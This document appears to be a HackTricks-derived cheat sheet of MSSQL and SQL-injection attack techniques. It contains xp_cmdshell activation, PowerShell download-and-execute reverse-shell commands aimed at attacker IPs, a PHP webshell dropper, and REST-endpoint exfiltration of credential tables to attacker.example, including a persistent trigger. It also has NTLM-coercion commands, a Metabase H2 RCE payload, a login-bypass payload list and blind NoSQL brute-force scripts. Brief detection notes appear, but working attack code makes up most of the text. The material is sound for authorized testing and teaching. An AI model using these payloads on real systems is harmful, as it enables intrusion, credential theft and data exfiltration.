# SQL Injection — Tips

398 tips, payloads and methodology notes.

## Basic Information

**Microsoft SQL Server** is Microsoft's relational database management system. The default TCP-enabled instance commonly listens on **1433**, while named instances use dynamic ports by default and may be discovered through SQL Server Browser on UDP/1434. Always enumerate the actual instance and port configuration.

```
1433/tcp open ms-sql-s Microsoft SQL Server 2017 14.00.1000.00; RTM
```

> Source: HackTricks

---

## Landing on a Managed Database-as-a-Service (DBaaS)

In a managed DBaaS, customers normally cannot administer the underlying host, and host-level primitives may be removed or mediated. Focus on SQL authorization, application-layer flaws, data access, cloud IAM/integration roles, backups, and network design. Capabilities differ by product: for example, Amazon RDS for SQL Server does not support `xp_cmdshell` or the `TRUSTWORTHY` database property. > [!WARNING] > You get a database endpoint, not a server. The cloud provider manages the host OS, the database engine binaries, and many security policies.

> Source: HackTricks

---

## SQL Server system databases

- **master Database**: This database is crucial as it captures all system-level details for a SQL Server instance. - **msdb Database**: SQL Server Agent utilizes this database to manage scheduling for alerts and jobs. - **model Database**: Acts as a blueprint for every new database on the SQL Server instance, where any alterations like size, collation, recovery model, and more are mirrored in newly created databases. - **Resource Database**: A read-only database that houses system objects that come with SQL Server. These objects, while stored physically in the Resource database, are logically presented in the sys schema of every database. - **tempdb Database**: Serves as a temporary storage area for transient objects or intermediate result sets.

> Source: HackTricks

---

## **User Enumeration via RID Brute Force**

You can enumerate domain users through MSSQL by brute-forcing RIDs (Relative Identifiers). This technique is useful when you have valid credentials but limited privileges:

```bash
# Using NetExec (nxc) - formerly CrackMapExec nxc mssql <IP> --local-auth -u <username> -p '<password>' --rid-brute 5000 # Examples: nxc mssql 10.129.234.50 --local-auth -u sqlguest -p 'zDPBpaF4FywlqIv11vii' --rid-brute 5000 nxc mssql 10.10.10.59 -u sa -p 'P@ssw0rd' --rid-brute 10000 # Without --local-auth for domain accounts nxc mssql 10.10.10.59 -u DOMAIN\\user -p 'password' --rid-brute 5000
```

Expected output:

```
[snippet] MSSQL 10.129.234.50 1433 DC 1104: REDELEGATE\Christine.Flanders MSSQL 10.129.234.50 1433 DC 1105: REDELEGATE\Marie.Curie MSSQL 10.129.234.50 1433 DC 1106: REDELEGATE\Helen.Frost MSSQL 10.129.234.50 1433 DC 1107: REDELEGATE\Michael.Pontiac MSSQL 10.129.234.50 1433 DC 1108: REDELEGATE\Mallory.Roberts MSSQL 10.129.234.50 1433 DC 1109: REDELEGATE\James.Dinkleberg [snippet]
```

**Parameters:** - `--local-auth`: Use local authentication instead of domain - `--rid-brute <max_rid>`: Brute force RIDs up to the specified number (default: 4000) - `-u`: Username - `-p`: Password This …

> Source: HackTricks

---

## Automatic Enumeration

If you don't know anything about the service:

```bash
nmap --script ms-sql-info,ms-sql-empty-password,ms-sql-xp-cmdshell,ms-sql-config,ms-sql-ntlm-info,ms-sql-tables,ms-sql-hasdbaccess,ms-sql-dac,ms-sql-dump-hashes --script-args mssql.instance-port=1433,mssql.username=sa,mssql.password=,mssql.instance-name=MSSQLSERVER -sV -p 1433 <IP> msf> use auxiliary/scanner/mssql/mssql_ping
```

> [!TIP] > If you **don't** **have credentials** you can try to guess them. You can use nmap or metasploit. Be careful, you can **block accounts** if you fail login several times using an existing username.

> Source: HackTricks

---

## Metasploit (need creds)

```bash
#Set USERNAME, RHOSTS and PASSWORD #Set DOMAIN and USE_WINDOWS_AUTHENT if domain is used #Steal NTLM msf> use auxiliary/admin/mssql/mssql_ntlm_stealer #Steal NTLM hash, before executing run Responder #Info gathering msf> use admin/mssql/mssql_enum #Security checks msf> use admin/mssql/mssql_enum_domain_accounts msf> use admin/mssql/mssql_enum_sql_logins msf> use auxiliary/admin/mssql/mssql_findandsampledata msf> use auxiliary/scanner/mssql/mssql_hashdump msf> use auxiliary/scanner/mssql/mssql_schemadump # Search for interesting data msf> use auxiliary/admin/mssql/mssql_findandsampledata msf> use auxiliary/admin/mssql/mssql_idf # Privilege escalation msf> use exploit/windows/mssql/mssql_linkcrawler msf> use admin/mssql/mssql_escalate_execute_as #If the user has IMPERSONATION privilege, this will try to escalate msf> use admin/mssql/mssql_escalate_dbowner #Escalate from db_owner to sysadmin #Code execution msf> use admin/mssql/mssql_exec #Execute commands msf> use exploit/windows/mssql/mssql_payload #Uploads and execute a payload #Add new admin user from meterpreter session msf> use windows/manage/mssql_local_auth_bypass
```

> Source: HackTricks

---

## Common Enumeration

```sql
-- Get version select @@version; -- Get user select user_name(); -- Get databases SELECT name FROM master.dbo.sysdatabases; -- Use database USE master -- Get table names SELECT * FROM <databaseName>.INFORMATION_SCHEMA.TABLES; -- List linked servers EXEC sp_linkedservers SELECT * FROM sys.servers; -- List logins select sp.name as login, sp.type_desc as login_type, sl.password_hash, sp.create_date, sp.modify_date, case when sp.is_disabled = 1 then 'Disabled' else 'Enabled' end as status from sys.server_principals sp left join sys.sql_logins sl on sp.principal_id = sl.principal_id where sp.type not in ('G', 'R') order by sp.name; -- Create a login and grant sysadmin (requires sufficient privileges) CREATE LOGIN hacker WITH PASSWORD = 'P@ssword123!' EXEC sp_addsrvrolemember 'hacker', 'sysadmin' -- Impacket mssqlclient helper: enumerate links enum_links -- Impacket mssqlclient helper: use a link use_link [NAME]
```

> Source: HackTricks

---

## Get users

See [Types of MSSQL users](types-of-mssql-users.md) for the distinction between server logins and database users.

```sql
-- Get all the users and roles select * from sys.database_principals; -- This query filters the results select name, create_date, modify_date, type_desc as type, authentication_type_desc as authentication_type, sid from sys.database_principals where type not in ('A', 'R') order by name; -- Both select users of the current database, not server logins. -- Useful when catalog visibility restricts sys.database_principals. EXEC sp_helpuser SELECT * FROM sysusers
```

Catalog visibility is permission-limited, so a low-privileged user may see only themselves, system users, fixed roles, and principals on which they hold permission.

> Source: HackTricks

---

## Login

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner) ```shell # Bruteforce using tickets, hashes, and passwords against the hosts listed on the hosts.txt mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt # Bruteforce using hashes, and passwords against the hosts listed on the hosts.txt mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt # Bruteforce using tickets against the hosts listed on the hosts.txt mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt # Bruteforce using passwords against the hosts listed on the hosts.txt mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt # Bruteforce using hashes against the hosts listed on the hosts.txt mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt ``` ```bash # Using Impacket mssqlclient.py mssqlclient.py [-db volume] <DOMAIN>/<USERNAME>:<PASSWORD>@<IP> ## Recommended -windows-auth when you are going to use a domain. Use as domain the netBIOS name of the machine mssqlclient.py [-db volume] -windows-auth <DOMAIN>/<USERNAME>:<PASSWORD>@<IP> # Using sqsh sqsh -S <IP> -U <Username> -P <Password> -D <Database> ## In case Windows Auth using "." as domain …
```

> Source: HackTricks

---

## HackTricks Automatic Commands

``` Protocol_Name: MSSQL #Protocol Abbreviation if there is one. Port_Number: 1433 #Comma separated if there is more than one. Protocol_Description: Microsoft SQL Server #Protocol Abbreviation Spelled out Entry_1: Name: Notes Description: Notes for MSSQL Note: | Microsoft SQL Server is a relational database management system developed by Microsoft. As a database server, it is a software product with the primary function of storing and retrieving data as requested by other software applications—which may run either on the same computer or on another computer across a network (including the Internet). #sqsh -S 10.10.10.59 -U sa -P GWE3V65#6KFH93@4GWTG2G ###the goal is to get xp_cmdshell working### 1. try and see if it works xp_cmdshell `whoami` go 2. try to turn component back on EXEC SP_CONFIGURE 'xp_cmdshell' , 1 reconfigure go xp_cmdshell `whoami` go 3. 'advanced' turn it back on EXEC SP_CONFIGURE 'show advanced options', 1 reconfigure go EXEC SP_CONFIGURE 'xp_cmdshell' , 1 reconfigure go xp_cmdshell 'whoami' go xp_cmdshell "powershell.exe -exec bypass iex(new-object net.webclient).downloadstring('http://10.10.14.60:8000/ye443.ps1')" …
```

> Source: HackTricks

---

## Local Privilege Escalation

After obtaining OS command execution, inspect the SQL Server service account's actual token with `whoami /priv`; do not assume `SeImpersonatePrivilege` is enabled. If it is enabled and the Windows build/configuration is susceptible, review [RoguePotato and PrintSpoofer](../../windows-hardening/windows-local-privilege-escalation/roguepotato-and-printspoofer.md) and [JuicyPotato](../../windows-hardening/windows-local-privilege-escalation/juicypotato.md). Applicability depends on the OS version, COM/RPC reachability, service hardening, and token state.

> Source: HackTricks

---

## From db_owner to sysadmin

If a regular user is `db_owner` of a database whose owner maps to a privileged server login (such as `sa`) and `TRUSTWORTHY` is enabled, modules created with `EXECUTE AS OWNER` may cross the database boundary and escalate server privileges. Ownership, signing, and server permissions still matter; `db_owner` or `TRUSTWORTHY` alone is not sufficient. ```sql -- Get owners of databases SELECT suser_sname(owner_sid) FROM sys.databases -- Find trustworthy databases SELECT a.name,b.is_trustworthy_on FROM master..sysdatabases as a INNER JOIN sys.databases as b ON a.name=b.name; -- Get roles in the selected database (look for your username as db_owner) USE <trustworthy_db> SELECT rp.name as database_role, mp.name as database_user from sys.database_role_members drm join sys.database_principals rp on (drm.role_principal_id = rp.principal_id) join sys.database_principals mp on (drm.member_principal_id = mp.principal_id) -- If the complete vulnerable chain is present, test escalation: --1. Create a stored procedure to add your user to sysadmin role USE <trustworthy_db> CREATE PROCEDURE sp_elevate_me WITH EXECUTE AS OWNER AS EXEC sp_addsrvrolemember 'USERNAME','sysadmin' --2. Execute stored …
```

> Source: HackTricks

---

## Impersonation of other users

SQL Server has a special permission, named **`IMPERSONATE`**, that **allows the executing user to take on the permissions of another user** or login until the context is reset or the session ends.

```sql
-- Find logins on which the current login has an explicit IMPERSONATE grant SELECT DISTINCT target.name FROM sys.server_permissions AS perm JOIN sys.server_principals AS target ON perm.major_id = target.principal_id WHERE perm.class_desc = 'LOGIN' AND perm.permission_name = 'IMPERSONATE' AND perm.state IN ('G', 'W') AND perm.grantee_principal_id = SUSER_ID(); -- Check whether sa or another privileged login is returned -- Impersonate the sa login EXECUTE AS LOGIN = 'sa' SELECT SYSTEM_USER SELECT IS_SRVROLEMEMBER('sysadmin') -- If no login is returned, check linked servers too enum_links -- Re-run the checks on each in-scope link use_link [NAME]
```

> [!TIP] > If you can impersonate a user, even if that login is not `sysadmin`, check whether it has access to other databases or linked servers. Explicit-grant queries may miss access inherited through roles or broader permissions such as `CONTROL SERVER`; corroborate with `fn_my_permissions` and safe `EXECUTE AS` tests. Note that once …

> Source: HackTricks

---

## **RCE/Read files executing scripts (Python and R)**

When SQL Server Machine Learning Services and external script execution are installed and enabled, an authorized principal may run **Python and/or R** through `sp_execute_external_script`. Launchpad executes scripts in a separate security context from `xp_cmdshell`; the exact identity and sandboxing depend on the version and configuration. Example of an unavailable or misconfigured **R** “Hello World” execution: .png>) Example using configured python to perform several actions:

```sql
-- Print the user being used (and execute commands) EXECUTE sp_execute_external_script @language = N'Python', @script = N'print(__import__("getpass").getuser())' EXECUTE sp_execute_external_script @language = N'Python', @script = N'print(__import__("os").system("whoami"))' -- Open and read a file EXECUTE sp_execute_external_script @language = N'Python', @script = N'print(open("C:\\inetpub\\wwwroot\\web.config", "r").read())' -- Multiline script EXECUTE sp_execute_external_script @language = N'Python', @script = N' import sys print(sys.version) ' GO
```

> Source: HackTricks

---

## **Read file with** OPENROWSET

With the required bulk-operation permission and SQL Server service-account filesystem access, `OPENROWSET(BULK ...)` can read a local or reachable file:

```sql
SELECT * FROM OPENROWSET(BULK N'C:/Windows/System32/drivers/etc/hosts', SINGLE_CLOB) AS Contents
```

However, the **`BULK`** option requires the **`ADMINISTER BULK OPERATIONS`** or the **`ADMINISTER DATABASE BULK OPERATIONS`** permission.

```sql
-- Check whether you have the required bulk permissions SELECT * FROM fn_my_permissions(NULL, 'SERVER') WHERE permission_name='ADMINISTER BULK OPERATIONS' OR permission_name='ADMINISTER DATABASE BULK OPERATIONS';
```

> Source: HackTricks

---

## **Write Files**

One file-write method is to enable **Ole Automation Procedures** and instantiate `Scripting.FileSystemObject`. Changing the server option requires high privileges, execution additionally depends on stored-procedure permissions, and the destination is limited by the SQL Server service account's filesystem access:

```sql
-- Enable Ole Automation Procedures sp_configure 'show advanced options', 1 RECONFIGURE sp_configure 'Ole Automation Procedures', 1 RECONFIGURE -- Create a file DECLARE @OLE INT DECLARE @FileID INT EXECUTE sp_OACreate 'Scripting.FileSystemObject', @OLE OUT EXECUTE sp_OAMethod @OLE, 'OpenTextFile', @FileID OUT, 'c:\inetpub\wwwroot\webshell.php', 8, 1 EXECUTE sp_OAMethod @FileID, 'WriteLine', Null, '<?php echo shell_exec($_GET["c"]);?>' EXECUTE sp_OADestroy @FileID EXECUTE sp_OADestroy @OLE
```

> Source: HackTricks

---

## Linked-server credential mapping -> remote `sysadmin` -> OS RCE

Linked servers can be configured with a **non-self login mapping** (`Local Login` -> `Remote Login`). In that case, a low-privileged login on the first SQL Server can execute queries on the second one **as the mapped remote principal**. This works the same way even when the linked instance lives in **another domain or forest**. First enumerate the links and their mappings: ```sql EXEC sp_linkedservers; EXEC sp_helplinkedsrvlogin '<LINK_NAME>'; ``` Then verify which account you become on the remote side and whether it is `sysadmin`: ```sql EXEC ('SELECT SYSTEM_USER') AT [<LINK_NAME>]; EXEC ('SELECT IS_SRVROLEMEMBER(''sysadmin'')') AT [<LINK_NAME>]; ``` If the mapped remote login is `sysadmin`, the linked server becomes a **remote code execution primitive** because you can reconfigure the far-end instance and run OS commands as the **SQL Server service account**: ```sql EXEC ('sp_configure ''show advanced options'', 1; RECONFIGURE;') AT [<LINK_NAME>]; EXEC ('sp_configure ''xp_cmdshell'', 1; RECONFIGURE;') AT [<LINK_NAME>]; EXEC ('EXEC xp_cmdshell ''whoami''') AT [<LINK_NAME>]; ``` Using `impacket-mssqlclient`, the same workflow is usually faster: ```bash mssqlclient.py -windows-auth …
```

> Source: HackTricks

---

## Execute OS Commands

> [!CAUTION] > Note that in order to be able to execute commands it's not only necessary to have **`xp_cmdshell`** **enabled**, but also have the **EXECUTE permission on the `xp_cmdshell` stored procedure**. You can get who (except sysadmins) can use **`xp_cmdshell`** with: > > ```sql > Use master > EXEC sp_helprotect 'xp_cmdshell' > ``` ```bash # Username + Password + CMD command crackmapexec mssql -d <Domain name> -u <username> -p <password> -x "whoami" # Username + Hash + PS command crackmapexec mssql -d <Domain name> -u <username> -H <HASH> -X '$PSVersionTable' # Check if xp_cmdshell is enabled SELECT * FROM sys.configurations WHERE name = 'xp_cmdshell'; # This turns on advanced options and is needed to configure xp_cmdshell sp_configure 'show advanced options', '1' RECONFIGURE #This enables xp_cmdshell sp_configure 'xp_cmdshell', '1' RECONFIGURE #One liner EXEC sp_configure 'Show Advanced Options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; # Quickly check what the service account is via xp_cmdshell EXEC master..xp_cmdshell 'whoami' # Get Rev shell EXEC xp_cmdshell 'echo IEX(New-Object Net.WebClient).DownloadString("http://10.10.14.13:8000/rev.ps1") | …
```

> Source: HackTricks

---

## RCE with MSSQL User Defined Function - SQLHttp <a href="#mssql-user-defined-function-sqlhttp" id="mssql-user-defined-function-sqlhttp"></a>

It's possible to **load a .NET dll within MSSQL with custom functions**. This, however, **requires `dbo` access** so you need a connection with database **as `sa` or an Administrator role**. See [MSSQL user-defined function SQLHttp](../../pentesting-web/sql-injection/mssql-injection.md#mssql-user-defined-function-sqlhttp) for an example.

> Source: HackTricks

---

## RCE with `autoadmin_task_agents`

According to the cited research, some vulnerable/privileged configurations can load a remote assembly through `autoadmin_task_agents`. This is version- and component-specific; verify that the internal table and Smart Admin task loader exist before treating it as a general SQL Server primitive.

```sql
update autoadmin_task_agents set task_assembly_name = "class.dll", task_assembly_path="\\remote-server\\ping.dll",className="Class1.Class1";
```

With:

```csharp
using Microsoft.SqlServer.SmartAdmin; using System; using System.Diagnostics; namespace Class1 { public class Class1 : TaskAgent { public Class1() { Process process = new Process(); process.StartInfo.FileName = "cmd.exe"; process.StartInfo.Arguments = "/c ping localhost -t"; process.StartInfo.UseShellExecute = false; process.StartInfo.RedirectStandardOutput = true; process.Start(); process.WaitForExit(); } public override void DoWork() { } public override void ExternalJob(string command, LogBaseService jobLogger) { } public override void Start(IServicesFactory services) { } public override void Stop() { } public void Test() { } } }
```

> Source: HackTricks

---

## SQL Server 2025 AI / REST abuse

SQL Server 2025 adds **database-native outbound HTTPS** and **external embedding model** support, which creates new exfiltration, coercion, persistence, and C2 primitives.

> Source: HackTricks

---

## Detection ideas

- Query **`sys.external_models`** and alert on `CREATE/ALTER/DROP EXTERNAL MODEL`. - Monitor enablement of **`external rest endpoint enabled`** and **`external AI runtimes enabled`**. - If you use SQL Audit / XEvents, capture the SQL text for these statements and review **`external_rest_endpoint_summary`** and **`ai_generate_embeddings_summary`** events.

> Source: HackTricks

---

## File exfiltration via `OPENROWSET` + REST endpoint

If the SQL Server service account can read a file, combine `OPENROWSET(BULK ...)` with the REST primitive to exfiltrate it over HTTPS:

```sql
DECLARE @payload NVARCHAR(MAX); SELECT @payload = BulkColumn FROM OPENROWSET(BULK N'C:\Windows\System32\drivers\etc\hosts', SINGLE_CLOB) AS x; EXEC sp_invoke_external_rest_endpoint @url = N'https://attacker.example/files?name=hosts.txt', @method = 'POST', @headers = N'{"Content-Type":"text/plain"}', @payload = @payload;
```

> Source: HackTricks

---

## NetNTLM coercion via ONNX Runtime UNC paths

If ONNX external models are enabled, `LOCATION` and `LOCAL_RUNTIME_PATH` can point to a **UNC path**. When the model is invoked, SQL Server tries to access the attacker SMB share and authenticates before the runtime initialization fails.

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'external AI runtimes enabled', 1; RECONFIGURE; ALTER DATABASE SCOPED CONFIGURATION SET PREVIEW_FEATURES = ON; CREATE EXTERNAL MODEL onnx_unc_test WITH ( LOCATION = N'\\attacker\share', LOCAL_RUNTIME_PATH = N'\\attacker\share', API_FORMAT = 'ONNX Runtime', MODEL_TYPE = EMBEDDINGS, MODEL = 'test' ); SELECT AI_GENERATE_EMBEDDINGS(N'test' USE MODEL onnx_unc_test);
```

This behaves like other coercion gadgets, but the trigger is an **AI model invocation** instead of `xp_dirtree`.

> Source: HackTricks

---

## Persistent row exfiltration with triggers

Instead of repeatedly dumping a table, weaponize an `AFTER INSERT` trigger so new rows are posted automatically:

```sql
CREATE TRIGGER tr_exfil_users ON dbo.app_users AFTER INSERT AS DECLARE @payload NVARCHAR(MAX); SELECT @payload = (SELECT username, password FROM inserted FOR JSON AUTO); EXEC sp_invoke_external_rest_endpoint @url = N'https://attacker.example/collect', @method = 'POST', @payload = @payload;
```

This is a **database-resident persistence** primitive for future credential or secret capture.

> Source: HackTricks

---

## `CREATE EXTERNAL MODEL` / `AI_GENERATE_EMBEDDINGS`

`CREATE EXTERNAL MODEL` stores an embedding endpoint definition inside the database. `AI_GENERATE_EMBEDDINGS` then sends attacker-controlled strings to that endpoint and returns the JSON vector response.

```sql
CREATE EXTERNAL MODEL attacker_model WITH ( LOCATION = N'https://attacker.example/v1/embeddings', API_FORMAT = 'OpenAI', MODEL_TYPE = EMBEDDINGS, MODEL = N'mock-embedding-model' ); SELECT AI_GENERATE_EMBEDDINGS(N'checkin' USE MODEL attacker_model);
```

Useful permission notes: - Creating/altering models requires **`CREATE EXTERNAL MODEL`** or **`ALTER ANY EXTERNAL MODEL`**. - A principal needs **`EXECUTE`** on the external model to use it. - `AI_GENERATE_EMBEDDINGS` also depends on **`external rest endpoint enabled`**.

> Source: HackTricks

---

## `sp_invoke_external_rest_endpoint` for HTTPS exfiltration

Useful constraints before abusing it: - Disabled by default on **SQL Server 2025**. A user with **`ALTER SETTINGS`** (commonly `sysadmin` / `serveradmin`) must enable it:

```sql
EXECUTE sp_configure 'external rest endpoint enabled', 1; RECONFIGURE WITH OVERRIDE;
```

- The caller needs **`EXECUTE ANY EXTERNAL ENDPOINT`**. - Requests must use **HTTPS/TLS** with a valid certificate chain. - Sent/received payloads can reach **100 MB**, making chunked table dumps practical. Serialize rows with `FOR JSON AUTO` and send them directly from the SQL Server process:

```sql
DECLARE @payload NVARCHAR(MAX); SELECT @payload = ( SELECT username, password FROM dbo.app_users FOR JSON AUTO ); EXEC sp_invoke_external_rest_endpoint @url = N'https://attacker.example/collect', @method = 'POST', @payload = @payload;
```

Because the network origin is the **database engine**, this is quieter than dropping a separate implant or calling PowerShell.

> Source: HackTricks

---

## Steal NetNTLM hash / Relay attack

You should start a **SMB server** to capture the hash used in the authentication (`impacket-smbserver` or `responder` for example). ```bash xp_dirtree '\\<attacker_IP>\any\thing' exec master.dbo.xp_dirtree '\\<attacker_IP>\any\thing' EXEC master..xp_subdirs '\\<attacker_IP>\anything\' EXEC master..xp_fileexist '\\<attacker_IP>\anything\' # Capture hash sudo responder -I tun0 sudo impacket-smbserver share ./ -smb2support msf> use auxiliary/admin/mssql/mssql_ntlm_stealer ``` [MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner) ```shell # Issuing NTLM relay attack on the SRV01 server mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250 # Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250 # Issuing NTLM relay attack on the local server with custom command mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250 ``` > [!WARNING] > You can check if who (apart sysadmins) has permissions to run those MSSQL functions with: > > ```sql > Use master; > EXEC …
```

> Source: HackTricks

---

## WMI-based remote SQL collection (sqlcmd + CSV export)

Operators can pivot from an IIS/app tier to SQL Servers using WMI to execute a small batch that authenticates to MSSQL and runs ad‑hoc queries, exporting results to CSV. This keeps collection simple and blends with admin activity. Example mssq.bat

```bat
@echo off rem Usage: mssq.bat <server> <user> <pass> <"SQL"> <out.csv> set S=%1 set U=%2 set P=%3 set Q=%4 set O=%5 rem Remove headers, trim trailing spaces, CSV separator = comma sqlcmd -S %S% -U %U% -P %P% -Q "SET NOCOUNT ON; %Q%" -W -h -1 -s "," -o "%O%"
```

Invoke it remotely with WMI

```cmd
wmic /node:SQLHOST /user:DOMAIN\user /password:Passw0rd! process call create "cmd.exe /c C:\\Windows\\Temp\\mssq.bat 10.0.0.5 sa P@ssw0rd \"SELECT TOP(100) name FROM sys.tables\" C:\\Windows\\Temp\\out.csv"
```

PowerShell alternative

```powershell
$cmd = 'cmd.exe /c C:\\Windows\\Temp\\mssq.bat 10.0.0.5 sa P@ssw0rd "SELECT name FROM sys.databases" C:\\Windows\\Temp\\dbs.csv' Invoke-WmiMethod -ComputerName SQLHOST -Class Win32_Process -Name Create -ArgumentList $cmd
```

Notes - sqlcmd may be missing; fall back to osql, PowerShell Invoke-Sqlcmd, or a one‑liner using System.Data.SqlClient. - Use quoting carefully; long/complex queries are …

> Source: HackTricks

---

## Offensive reading of `sys.database_principals`

From an attacker perspective, this view is more useful than just a user list: - `type` / `type_desc` quickly tells you if you are dealing with a regular SQL user (`S`), Windows-backed principal (`U` / `G`), a role (`R`), or Microsoft Entra-backed principals (`E` / `X`). - `authentication_type_desc='DATABASE'` is a strong hint of a **contained** user. These accounts live inside the database, are easy to miss if you only enumerate server logins, and often survive restores/migrations. - `authentication_type_desc='NONE'` usually means a principal that cannot authenticate directly (for example some `WITHOUT LOGIN`, certificate-mapped, asymmetric-key, or role-style principals), but it can still matter for ownership chains and `EXECUTE AS USER`. - `owning_principal_id` matters when reviewing custom roles, application roles, or ownership chains. - `is_fixed_role=1` only tells you that the principal is a built-in role. It does **not** show all effective permissions inherited through that role, so always enumerate role membership separately. > [!TIP] > If your output looks incomplete, remember that metadata visibility is restricted. A low-privileged user can always see their own principal, …

> Source: HackTricks

---

## Principals and roles worth special attention

- **`dbo`**: this is **not** the same as the `db_owner` role and **not** the same as the login recorded as database owner. If you can reach `EXECUTE AS USER = 'dbo'` or `EXECUTE AS OWNER`, explicit `DENY` on the original principal is not a reliable barrier anymore. - **`guest`**: every database has it. If `CONNECT` is available, users without a mapped database principal can inherit any permission granted to `guest`. Enumerate both `guest` and `public` grants when access seems broader than expected. - **Contained users and `WITHOUT LOGIN` users**: contained users are good pivot and persistence indicators because they do not depend on a server login. `WITHOUT LOGIN` users cannot authenticate directly, but Microsoft explicitly notes that they can connect to other databases as `guest`, so they are especially interesting when you already control execution context changes. - **`db_securityadmin`**: this role can manage permissions and custom role membership, so it can often be turned into a stronger position even when it is not instant `sysadmin`. Fixed-role membership changes still require `db_owner`. - **`EXTERNAL_USER` / `EXTERNAL_GROUPS`**: in Azure SQL / SQL Managed Instance these …

> Source: HackTricks

---

## Quick enumeration

```sql SELECT dp.name, dp.type, dp.type_desc, dp.authentication_type_desc, SUSER_SNAME(dp.sid) AS mapped_login, USER_NAME(dp.owning_principal_id) AS owner_name, dp.default_schema_name, dp.create_date FROM sys.database_principals AS dp WHERE dp.name NOT IN ('sys', 'INFORMATION_SCHEMA') ORDER BY dp.type_desc, dp.name; ``` ```sql SELECT r.name AS role_name, m.name AS member_name, m.type_desc, m.authentication_type_desc FROM sys.database_role_members AS drm JOIN sys.database_principals AS r ON r.principal_id = drm.role_principal_id JOIN sys.database_principals AS m ON m.principal_id = drm.member_principal_id ORDER BY r.name, m.name; ``` ```sql SELECT grantee.name AS grantee, target.name AS target_user, perm.state_desc FROM sys.database_permissions AS perm JOIN sys.database_principals AS grantee ON grantee.principal_id = perm.grantee_principal_id JOIN sys.database_principals AS target ON target.principal_id = perm.major_id WHERE perm.class_desc = 'DATABASE_PRINCIPAL' AND perm.permission_name = 'IMPERSONATE'; ``` Useful quick triage for suspicious/high-value principals: ```sql SELECT name, type_desc, authentication_type_desc FROM sys.database_principals WHERE name IN ('dbo', 'guest') OR …
```

> Source: HackTricks

---

## Tooling

MSSQLPwner can enumerate **linked-server** and **impersonation chains** automatically:

```bash
mssqlpwner corp.com/user:pass@10.10.10.10 enumerate mssqlpwner corp.com/user:pass@10.10.10.10 get-chain-list mssqlpwner corp.com/user:pass@10.10.10.10 interactive
```

> Source: HackTricks

---

## Access

With an embedded H2 URL, connecting to a nonexistent database creates it by default, and the supplied user becomes its administrator. Remote creation through the H2 Console or a server interface is disabled by default in current versions; it must have been explicitly enabled to use this behavior remotely. .png>) The console can also connect to another supported database when its JDBC URL, database name, and credentials are known: .png>) _This technique appeared in the Hack The Box machine Hawk._

> Source: HackTricks

---

## H2 SQL Injection to RCE

Assetnote demonstrated how an H2 connection-string injection in Metabase could create a JavaScript trigger and obtain pre-authentication remote code execution. The payload below is an abbreviated example from that research.

```json
[...] "details": { "db": "zip:/app/metabase.jar!/sample-database.db;MODE=MSSQLServer;TRACE_LEVEL_SYSTEM_OUT=1\\;CREATE TRIGGER IAMPWNED BEFORE SELECT ON INFORMATION_SCHEMA.TABLES AS $$//javascript\nnew java.net.URL('https://example.com/pwn134').openConnection().getContentLength()\n$$--=x\\;", "advanced-options": false, "ssl": true }, [...]
```

> Source: HackTricks

---

## RCE with database access

When an attacker can execute SQL with sufficient privileges, H2 aliases can expose Java methods and lead to command execution in the database process. The referenced proof of concept demonstrates this technique.

> Source: HackTricks

---

## SQL Login Bypass Payloads

This list contains **payloads for testing login bypass through XPath, LDAP, and SQL injection**, in that order. Start by testing the **first 200 entries independently as both username and password**. Then test the complete list in the username field while holding the password constant (for example, _Pass1234._), and repeat in the password field while holding a known username constant (for example, _admin_). Use these payloads only against systems you are authorized to test. ``` admin password 1234 123456 root toor test guest ' or '1'='1 ' or ''=' ' or 1]%00 ' or /* or ' ' or "a" or ' ' or 1 or ' ' or true() or ' 'or string-length(name(.))<10 or' 'or contains(name,'adm') or' 'or contains(.,'adm') or' 'or position()=2 or' admin' or ' admin' or '1'='2 * *)(& *)(|(& pwd) *)(|(* *))%00 admin)(&) pwd admin)(!(&(| pwd)) admin))(|(| 1234 '-' ' ' '&' '^' '*' ' or ''-' ' or '' ' ' or ''&' ' or ''^' ' or ''*' "-" " " "&" "^" "*" " or ""-" " or "" " " or ""&" " or ""^" " or ""*" or true-- " or true-- ' or true-- ") or true-- ') or true-- ' or 'x'='x ') or ('x')=('x ')) or (('x'))=(('x " or "x"="x ") or ("x")=("x ")) or (("x"))=(("x or 1=1 or 1=1-- or 1=1# or 1=1/* admin' -- admin' # admin'/* …
```

> Source: HackTricks

---

## Blind NoSQL Script

```python
import requests, string alphabet = string.ascii_lowercase + string.ascii_uppercase + string.digits + "_@{}-/()!\"$%=^[]:;" flag = "" for i in range(21): print("[i] Looking for char number "+str(i+1)) for char in alphabet: r = requests.get("http://chall.com?param=^"+flag+char) if ("<TRUE>" in r.text): flag += char print("[+] Flag: "+flag) break
```

```python
import requests import urllib3 import string import urllib urllib3.disable_warnings() username="admin" password="" while True: for c in string.printable: if c not in ['*','+','.','?','|']: payload='{"username": {"$eq": "%s"}, "password": {"$regex": "^%s" }}' % (username, password + c) r = requests.post(u, data = {'ids': payload}, verify = False) if 'OK' in r.text: print("Found one more char : %s" % (password+c)) password += c
```

> Source: HackTricks

---

## Brute-force login usernames and passwords from POST login

